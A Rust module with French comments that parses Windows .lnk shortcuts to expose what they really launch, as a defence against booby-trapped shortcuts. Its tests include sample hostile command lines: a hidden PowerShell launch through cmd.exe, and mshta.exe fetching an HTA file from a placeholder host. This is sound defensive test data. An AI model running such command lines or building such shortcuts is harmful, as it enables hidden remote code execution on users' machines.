//! Lecture d'un raccourci Windows (.lnk) : ce qu'il lance vraiment, et avec quels arguments.
//!
//! Un raccourci reçu par internet peut lancer une commande en se faisant passer pour un
//! document. On le lit octet par octet, sans demander à Windows de l'ouvrir.

#[derive(Clone, Debug, Default, PartialEq)]
pub struct Link {
    pub target: String,
    pub args: String,
    /// S'ouvre réduit dans la barre des tâches.
    pub minimized: bool,
}

fn u16_at(d: &[u8], at: usize) -> Option<usize> {
    Some(u16::from_le_bytes(d.get(at..at.checked_add(2)?)?.try_into().ok()?) as usize)
}

fn u32_at(d: &[u8], at: usize) -> Option<usize> {
    Some(u32::from_le_bytes(d.get(at..at.checked_add(4)?)?.try_into().ok()?) as usize)
}

/// Texte sur un octet par lettre, jusqu'au zéro.
fn narrow(d: &[u8], at: usize) -> Option<String> {
    let rest = d.get(at..)?;
    let end = rest.iter().take(1024).position(|&c| c == 0)?;
    Some(rest[..end].iter().map(|&c| c as char).collect())
}

/// Texte sur deux octets par lettre, jusqu'au zéro.
fn wide(d: &[u8], at: usize) -> Option<String> {
    let units: Vec<u16> = d.get(at..)?.chunks_exact(2).take(1024).map(|c| u16::from_le_bytes([c[0], c[1]])).take_while(|&c| c != 0).collect();
    Some(String::from_utf16_lossy(&units))
}

pub fn parse(d: &[u8]) -> Option<Link> {
    const CLASS: [u8; 16] = [1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46];
    if u32_at(d, 0)? != 0x4C || d.get(4..20)? != CLASS {
        return None;
    }
    let flags = u32_at(d, 20)?;
    let mut link = Link { minimized: u32_at(d, 60)? == 7, ..Default::default() };
    let mut at = 76usize;
    if flags & 1 != 0 {
        at = at.checked_add(2 + u16_at(d, at)?)?;
    }
    if flags & 2 != 0 {
        let size = u32_at(d, at)?;
        let info = d.get(at..at.checked_add(size)?)?;
        let (header, kind) = (u32_at(info, 4)?, u32_at(info, 8)?);
        let text = |narrow_at: usize, wide_at: usize| {
            let unicode = (header >= 0x24).then(|| u32_at(info, wide_at)).flatten().filter(|o| *o != 0).and_then(|o| wide(info, o));
            unicode.or_else(|| u32_at(info, narrow_at).filter(|o| *o != 0).and_then(|o| narrow(info, o)))
        };
        let suffix = text(24, 32).unwrap_or_default();
        let base = if kind & 1 != 0 {
            text(16, 28)
        } else if kind & 2 != 0 {
            // Sur le réseau : « \\serveur\partage », puis la suite du chemin.
            u32_at(info, 20).and_then(|net| Some((net, u32_at(info, net.checked_add(8)?)?))).and_then(|(net, name)| narrow(info, net.checked_add(name)?))
        } else {
            None
        };
        if let Some(base) = base {
            link.target = if suffix.is_empty() || base.ends_with('\\') { base + &suffix } else { format!("{base}\\{suffix}") };
        }
        at = at.checked_add(size)?;
    }
    // Nom, chemin relatif, dossier de travail, arguments, icône : dans cet ordre, chacun s'il est là.
    let mut relative = String::new();
    for (bit, index) in [(4, 0), (8, 1), (0x10, 2), (0x20, 3), (0x40, 4)] {
        if flags & bit == 0 {
            continue;
        }
        let count = u16_at(d, at)?;
        let bytes = if flags & 0x80 != 0 { count * 2 } else { count };
        let raw = d.get(at + 2..(at + 2).checked_add(bytes)?)?;
        let text = if flags & 0x80 != 0 { String::from_utf16_lossy(&raw.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>()) } else { raw.iter().map(|&c| c as char).collect() };
        match index {
            1 => relative = text,
            3 => link.args = text,
            _ => {}
        }
        at += 2 + bytes;
    }
    // Blocs en plus : l'un d'eux donne la cible avec ses variables (« %windir%\… »).
    while link.target.is_empty() {
        let Some(size) = u32_at(d, at).filter(|s| *s >= 8) else { break };
        if u32_at(d, at + 4) == Some(0xA000_0001) && size >= 0x314 {
            link.target = wide(d, at + 8 + 260).filter(|t| !t.is_empty()).or_else(|| narrow(d, at + 8)).unwrap_or_default();
        }
        let Some(next) = at.checked_add(size) else { break };
        at = next;
    }
    if link.target.is_empty() {
        link.target = relative;
    }
    Some(link)
}

#[cfg(test)]
pub mod tests {
    use super::*;

    /// Fabrique un raccourci : cible dans le bloc de chemin (`true`) ou dans le bloc de variables.
    pub fn build(target: &str, args: &str, in_info: bool, minimized: bool) -> Vec<u8> {
        let mut d = vec![0u8; 76];
        d[..4].copy_from_slice(&0x4Cu32.to_le_bytes());
        d[4..20].copy_from_slice(&[1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46]);
        let flags = 0x80u32 | if in_info { 2 } else { 0x200 } | if args.is_empty() { 0 } else { 0x20 } | 1;
        d[20..24].copy_from_slice(&flags.to_le_bytes());
        d[60..64].copy_from_slice(&(if minimized { 7u32 } else { 1 }).to_le_bytes());
        // Une liste d'éléments quelconque, à sauter.
        d.extend_from_slice(&[6, 0, 4, 0, 0x1F, 0x50, 0, 0]);
        if in_info {
            let path: Vec<u8> = target.bytes().chain([0]).collect();
            let size = 28 + path.len() + 1;
            for v in [size as u32, 28, 1, 0, 28, 0, 28 + path.len() as u32] {
                d.extend_from_slice(&v.to_le_bytes());
            }
            d.extend_from_slice(&path);
            d.push(0);
        }
        if !args.is_empty() {
            let units: Vec<u16> = args.encode_utf16().collect();
            d.extend_from_slice(&(units.len() as u16).to_le_bytes());
            units.iter().for_each(|u| d.extend_from_slice(&u.to_le_bytes()));
        }
        if !in_info {
            let mut block = vec![0u8; 0x314];
            block[..4].copy_from_slice(&0x314u32.to_le_bytes());
            block[4..8].copy_from_slice(&0xA000_0001u32.to_le_bytes());
            for (i, u) in target.encode_utf16().enumerate() {
                block[268 + i * 2..270 + i * 2].copy_from_slice(&u.to_le_bytes());
            }
            d.extend_from_slice(&block);
        }
        d.extend_from_slice(&[0; 4]);
        d
    }

    #[test]
    fn shows_what_a_shortcut_really_runs() {
        let l = parse(&build(r"C:\Windows\System32\cmd.exe", "/c start /min powershell -w hidden", true, true)).unwrap();
        assert_eq!(l, Link { target: r"C:\Windows\System32\cmd.exe".into(), args: "/c start /min powershell -w hidden".into(), minimized: true });
        let l = parse(&build(r"%windir%\system32\mshta.exe", "http://exemple.test/a.hta", false, false)).unwrap();
        assert_eq!((l.target.as_str(), l.args.as_str(), l.minimized), (r"%windir%\system32\mshta.exe", "http://exemple.test/a.hta", false));
        assert_eq!(parse(&build(r"D:\Jeux\jeu.exe", "", true, false)).unwrap().args, "");
        assert_eq!(parse(b"pas un raccourci"), None);
        assert_eq!(parse(&[0x4C, 0, 0, 0]), None);
        // Un raccourci abîmé ou piégé ne fait jamais planter la lecture.
        let good = build(r"C:\Windows\System32\cmd.exe", "/c echo", true, false);
        let mut seed = 3u64;
        for round in 0..4000 {
            let mut d = good.clone();
            for _ in 0..1 + round % 5 {
                seed = seed.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
                let at = 20 + (seed >> 20) as usize % (d.len() - 20);
                d[at] = (seed >> 50) as u8;
            }
            d.truncate(20 + (seed >> 12) as usize % d.len());
            let _ = parse(&d);
        }
    }

    /// Les raccourcis du menu Démarrage de Windows : la lecture maison dit comme Windows.
    #[test]
    fn agrees_with_windows_on_real_shortcuts() {
        crate::shell::start_com();
        let Some(data) = std::env::var_os("ProgramData") else { return };
        let mut dirs = vec![std::path::PathBuf::from(data).join(r"Microsoft\Windows\Start Menu\Programs")];
        let (mut read, mut same, mut both) = (0, 0, 0);
        while let Some(dir) = dirs.pop() {
            for e in std::fs::read_dir(&dir).into_iter().flatten().flatten() {
                let path = e.path();
                if path.is_dir() {
                    dirs.push(path);
                } else if path.extension().is_some_and(|x| x.eq_ignore_ascii_case("lnk")) {
                    let Some(mine) = std::fs::read(&path).ok().and_then(|d| parse(&d)) else { continue };
                    read += 1;
                    if let Some((theirs, args)) = crate::launch::link(&path) {
                        both += 1;
                        let expanded = crate::base::expand(&mine.target);
                        same += (expanded.eq_ignore_ascii_case(&theirs.to_string_lossy()) && mine.args == args) as u32;
                    }
                }
            }
        }
        assert!(read >= 5, "{read} raccourcis lus");
        assert!(same * 10 >= both * 7, "{same} d'accord sur {both}");
    }
}
